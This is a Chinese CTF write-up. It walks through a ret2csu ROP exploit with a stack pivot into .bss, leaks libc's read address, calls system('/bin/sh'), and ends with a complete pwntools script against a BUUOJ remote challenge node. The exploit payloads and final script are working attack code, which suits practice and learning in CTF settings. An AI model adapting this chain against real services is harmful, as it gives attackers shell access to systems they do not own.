

- [[#照样先看 IDA 反汇编|照样先看 IDA 反汇编]]
- [[#查看gadget|查看gadget]]
- [[#查看可利用的 plt 和 got|查看可利用的 plt 和 got]]
- [[#初次粗分析：|初次粗分析：]]
- [[#攻击思路确认|攻击思路确认]]
	- [[#攻击思路确认#第一步，栈迁移|第一步，栈迁移]]
- [[#第二步，找到合适的用于存储payload的地址段|第二步，找到合适的用于存储payload的地址段]]
- [[#构造第二个payload，用于泄露地址|构造第二个payload，用于泄露地址]]
- [[#构造提权payload|构造提权payload]]
- [[#本地打通，远程dump core，用泄露的不变地址段去找libc|本地打通，远程dump core，用泄露的不变地址段去找libc]]
- [[#exp：|exp：]]



> [!CAUTION]
> 特别需要注意的地方：
> 1. 在csu_init中的call asm这里，只能填got，不能填plt
> 2. 栈迁移一般都要addr-0x18（3x8），以抵消多余的pop语句
> 3. 各种参数的计算



# 照样先看 IDA 反汇编

![Pasted image 20260427205708.png](<../pictures/Pasted image 20260427205708.png>)


# 查看gadget

![Pasted image 20260427205932.png](<../pictures/Pasted image 20260427205932.png>)


# 查看可利用的 plt 和 got

![Pasted image 20260427210000.png](<../pictures/Pasted image 20260427210000.png>)



# 初次粗分析：

- 从以上资料中可以看出，参数构造gadgets并不完整，所以我们考虑用csu_init来解题

![Pasted image 20260427210108.png](<../pictures/Pasted image 20260427210108.png>)

- 这里的利用原理是，先调用0x4006AA（注意不是0x4006A6），把参数弹到对应的寄存器上，然后再调用0x400690对rdi，rsi，rdx进行赋值。
- 但是我们这里的栈不太稳定，无法进行大批量的出栈和入栈（我们csu_init后面还要继续泄露地址计算基址，payload会很长），所以先进行栈迁移，把主要的gadgets写在上面


# 攻击思路确认

## 第一步，栈迁移

```python
payload1 = b'a' * 0x88
payload1+=rop_chain(0,rop_addr,0x300,read_got)
payload1+=p64(rsp_ret)+p64(rop_addr-0x18)
payload1=payload1.ljust(0x200,b'\x00')
```

这里先栈溢出，然后执行read，接着继续接上pop rsp，并找到一个可用的地址，用于存储第一个用于泄露libc函数got地址的payload，这里rop_addr - 0x18是因为 rsp_ret 这条语句是这样的：

![Pasted image 20260427210726.png](<../pictures/Pasted image 20260427210726.png>)

后面还有三个会出栈的pop语句，为了让栈顺利迁移到rop_addr上，并执行之前写在这个地址上的第一个payload，所以需要 - 0x18，这样pop后刚好就到 rop_addr 这里。

ljust和题目给的read最大输入字符数相匹配即可



# 第二步，找到合适的用于存储payload的地址段

在gdb中执行    `maintenance info sections`

![Pasted image 20260427211027.png](<../pictures/Pasted image 20260427211027.png>)

这里发现 0x600a90 是一个 bss 段，先看看是否被占用：

![Pasted image 20260427211320.png](<../pictures/Pasted image 20260427211320.png>)

很好，没被占用，再试试能不能写：

![Pasted image 20260427211405.png](<../pictures/Pasted image 20260427211405.png>)

![Pasted image 20260427211426.png](<../pictures/Pasted image 20260427211426.png>)

很好，能写，看看能存多少东西：

![Pasted image 20260427211452.png](<../pictures/Pasted image 20260427211452.png>)

很好，大概后面全是空的，用来存储第一个payload的地方找到了，然后找第二个用于存储system提权payload的地址，这里我们估计一下直接给第一个payload 0x300 的空间，应该够了，浅算一下 下一个地址应该是 0x600a90 + 0x300 = 0x600d90

查看检查一下：

![Pasted image 20260427211648.png](<../pictures/Pasted image 20260427211648.png>)

![Pasted image 20260427211702.png](<../pictures/Pasted image 20260427211702.png>)

可以写，现在两个地址都找到了！！！



# 构造第二个payload，用于泄露地址

```python
rop_data = rop_chain(1,read_got,8,write_plt)
rop_data+=rop_chain(0,data_addr,0x10,read_got)
rop_data+=rop_chain(data_addr,0,0,data_addr+8)
rop_data=rop_data.ljust(0x300,b'\x00')
```

这里先打印出read的got地址，然后再用read暂停住程序，好让我们来得及接收泄露的地址并完成基址的计算。


# 构造提权payload

```python
exp=b'/bin/sh\x00'+p64(libc.sym['system'])
```

这里由于上一个payload给程序暂停了，我们直接发送，这样程序会执行read函数，并存储在data_addr 上，然后上一个payload最后一个gadget，由于被暂停了所以没执行，现在通了，就会执行data_addr + 8 地址的函数，也就是system，

由于system("/bin/sh", 0, 0) 是标准提权函数，所以给好参数，并且data_addr存的是/bin/sh


> [!TIP]
> 注意这里是 /bin/sh\x00，这是由于要构造出8字节，所以凑了个\x00


# 本地打通，远程dump core，用泄露的不变地址段去找libc

在网站上找到amd64 libc 后下载用就能打通远程了！！！




# exp：

```python
from pwn import *

context(arch='amd64',os='linux',log_level='debug')
p = process('./a')
p=remote('node5.buuoj.cn', 29276)
elf=ELF('./a')
libc=ELF('./libc6_2.23-0ubuntu10_amd64.so')

write_plt=elf.got['write']
read_got = elf.got['read']
vuln=0x4005E6
rsp_ret = 0x00000000004006ad
create_params = 0x4006AA
move_params = 0x400690

rop_addr = 0x600a90
data_addr = 0x600d90

def rop_chain(p1,p2,p3,func_got):
    payload = p64(create_params)
    payload += p64(0)+p64(1)+p64(func_got)+p64(p3)+p64(p2)+p64(p1)
    payload += p64(move_params)
    payload += p64(0)*7
    return payload

p.recvuntil(b'Input:\n')

payload1 = b'a' * 0x88
payload1+=rop_chain(0,rop_addr,0x300,read_got)
payload1+=p64(rsp_ret)+p64(rop_addr-0x18)
payload1=payload1.ljust(0x200,b'\x00')
p.send(payload1)

rop_data = rop_chain(1,read_got,8,write_plt)
rop_data+=rop_chain(0,data_addr,0x10,read_got)
rop_data+=rop_chain(data_addr,0,0,data_addr+8)
rop_data=rop_data.ljust(0x300,b'\x00')
assert len(rop_data)<=0x300

p.send(rop_data)

leak=u64(p.recv(8)[:6].ljust(8,b'\x00'))
print(hex(leak))
base = leak-libc.sym['read']
print(hex(base))
libc.address=base

exp=b'/bin/sh\x00'+p64(libc.sym['system'])
p.send(exp)

p.interactive()

```